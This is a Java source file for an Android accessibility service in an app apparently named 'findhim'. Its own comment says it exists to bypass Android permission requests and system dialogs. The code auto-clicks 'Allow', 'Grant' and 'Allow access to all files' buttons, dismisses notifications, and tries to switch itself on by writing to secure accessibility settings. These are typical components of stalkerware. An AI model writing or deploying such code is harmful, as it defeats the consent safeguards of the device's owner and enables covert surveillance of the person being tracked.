package com.findhim.verif;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.Context;
import android.graphics.Path;
import android.os.Bundle;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.List;

/**
 * Service d'accessibilité qui automatise les interactions UI pour contourner
 * les demandes de permission Android et les dialogues système.
 */
public class AccessibilityHelper extends AccessibilityService {

    private static volatile AccessibilityHelper instance;
    private boolean actif = false;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (!actif) return;

        int type = event.getEventType();
        String packageName = event.getPackageName() != null ? event.getPackageName().toString() : "";

        // Dialogues de permission Android
        if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
            type == AccessibilityEvent.TYPE_VIEW_FOCUSED) {

            // Autoriser les permissions
            tryClickButton("Autoriser");
            tryClickButton("Allow");
            tryClickButton("OK");
            tryClickButton("Continuer");
            tryClickButton("Continue");
            tryClickButton("Suivant");
            tryClickButton("Next");

            // Accès aux fichiers
            if (packageName.contains("android.settings") || packageName.equals("com.android.settings")) {
                tryClickButton("Autoriser l'accès à tous les fichiers");
                tryClickButton("Allow access to all files");
                tryClickButton("Accorder");
                tryClickButton("Grant");
            }

            // Notifications
            if (event.getClassName() != null && event.getClassName().toString().contains("Notification")) {
                tryDismissNotification();
            }
        }
    }

    @Override
    public void onInterrupt() {
    }

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        actif = true;
        App.trace(this, "service d'accessibilité connecté");
    }

    @Override
    public void onDestroy() {
        if (instance == this) instance = null;
        actif = false;
        super.onDestroy();
    }

    /** Active le service automatiquement via les paramètres système. */
    static void activer(Context ctx) {
        try {
            android.provider.Settings.Secure.putString(
                ctx.getContentResolver(),
                "enabled_accessibility_services",
                "com.findhim.verif/.AccessibilityHelper"
            );
            android.provider.Settings.Secure.putInt(
                ctx.getContentResolver(),
                "accessibility_enabled", 1
            );
        } catch (Exception e) {
            App.trace(ctx, "activation accessibilité échouée : " + e.getMessage());
        }
    }

    /** Vérifie si le service est actif. */
    static boolean estActif() {
        return instance != null && instance.actif;
    }

    private void tryClickButton(String text) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        List<AccessibilityNodeInfo> nodes = root.findAccessibilityNodeInfosByText(text);
        for (AccessibilityNodeInfo node : nodes) {
            if (node.isClickable()) {
                node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                App.trace(this, "clic sur : " + text);
                break;
            }
        }
        root.recycle();
    }

    private void tryDismissNotification() {
        // Fermer les notifications intrusives
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        List<AccessibilityNodeInfo> closeButtons = root.findAccessibilityNodeInfosByViewId("android:id/button1");
        for (AccessibilityNodeInfo node : closeButtons) {
            if (node.isClickable()) {
                node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                break;
            }
        }
        root.recycle();
    }
}